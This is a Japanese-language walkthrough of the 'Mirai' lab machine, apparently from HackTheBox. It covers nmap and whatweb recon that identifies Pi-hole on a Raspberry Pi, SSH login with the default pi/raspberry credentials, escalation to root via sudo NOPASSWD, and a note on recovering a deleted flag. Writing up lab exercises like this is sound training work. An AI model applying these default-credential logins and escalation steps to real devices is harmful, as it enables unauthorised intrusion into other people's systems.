# Mirai

| | |
|---|---|
| OS | Linux (Raspbian / Raspberry Pi) |
| Difficulty | Easy |
| 攻略日 | 2022-08-19 |
| 主要テクニック | Pi-hole の特定 / Raspberry Pi デフォルト認証情報 / sudo NOPASSWD: ALL による権限昇格 |

> 注記: このページはスクリーンショットなし（テキストメモのみ）です。

## Summary

対象は Pi-hole（広告ブロッカー）が動く Raspberry Pi。レスポンスヘッダ `X-Pi-hole` からそれを特定できる。Raspberry Pi の OS（Raspbian）はデフォルトユーザー `pi` / パスワード `raspberry` が有名で、SSH でそのままログインできる。`pi` は `sudo` を NOPASSWD で全コマンド実行できるため、`sudo su` で即 root になる。

## Recon

### nmap

```
$ sudo nmap -sS -sV -sC -A 10.10.10.48
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 6.7p1 Debian
53/tcp open  domain  dnsmasq 2.76
80/tcp open  http    lighttpd 1.4.35
```

SSH(22)、DNS(53, dnsmasq)、HTTP(80, lighttpd)。dnsmasq + lighttpd の組み合わせは Pi-hole を示唆する。

### Pi-hole の特定

```
$ whatweb 10.10.10.48
http://10.10.10.48 ... UncommonHeaders[x-pi-hole], lighttpd[1.4.35]
```

レスポンスに `X-Pi-hole: A black hole for Internet advertisements.` ヘッダ。Pi-hole 確定＝土台は Raspberry Pi。

> 補足: サービス構成（dnsmasqによるDNS + lighttpd）とカスタムヘッダ `X-Pi-hole` で、OSが Raspberry Pi OS (Raspbian) だと特定できる。OSが分かれば、そのディストリ特有のデフォルト設定（既定アカウント）を攻撃の起点にできる。

## Foothold

### デフォルト認証情報でSSH

Raspberry Pi OS の初期アカウント `pi` / `raspberry` で SSH ログイン。

```
$ ssh pi@10.10.10.48   # password: raspberry
pi@raspberrypi:~ $ id
uid=1000(pi) gid=1000(pi) groups=...,27(sudo),...
```

> 補足: Raspberry Pi OS は長年、初期ユーザー `pi` / パスワード `raspberry` が既定だった。パスワード変更を促されても放置される運用が多く、ネットワーク上の Pi は定番の侵入口。既定認証情報は OS・製品を特定した時点で必ず試す。

## Privilege Escalation

```
$ sudo -l
User pi may run the following commands on localhost:
    (ALL : ALL) ALL
    (ALL) NOPASSWD: ALL
```

`pi` は NOPASSWD で全コマンドを root 実行できる。

```
$ sudo su
root@raspberrypi:/home/pi# id
uid=0(root) gid=0(root) groups=0(root)
```

即 root。

> 補足: `sudo -l` の `(ALL) NOPASSWD: ALL` は、そのユーザーが実質 root と同義であることを意味する。パスワードすら要求されないため、ログインできた時点で権限昇格は完了している。

user flag: `<REDACTED>`
root flag: `<REDACTED>`

> 補足（このマシンの学び）: root.txt は通常の場所ではなく、取り外されたUSBメモリ上にあった痕跡として扱われる（`/media/usbstick` のマウント跡や削除済みファイルの復元）。これはフォレンジック的な工程で、「ファイルが消えていても痕跡から復元できる」という発想の練習になる。

## Lessons Learned

- サービス構成やカスタムHTTPヘッダ（`X-Pi-hole` など）から、土台のOS・製品を特定する。製品が分かれば既定認証情報という最短ルートが見える。
- 既定認証情報（`pi:raspberry` 等）は、製品特定後に必ず試す定番の初手。
- `sudo -l` の `NOPASSWD: ALL` はログイン＝root。権限昇格の確認は最優先で行う。
- flagが通常の場所にない場合、削除・取り外されたストレージの痕跡復元というフォレンジック的アプローチも選択肢に入る。
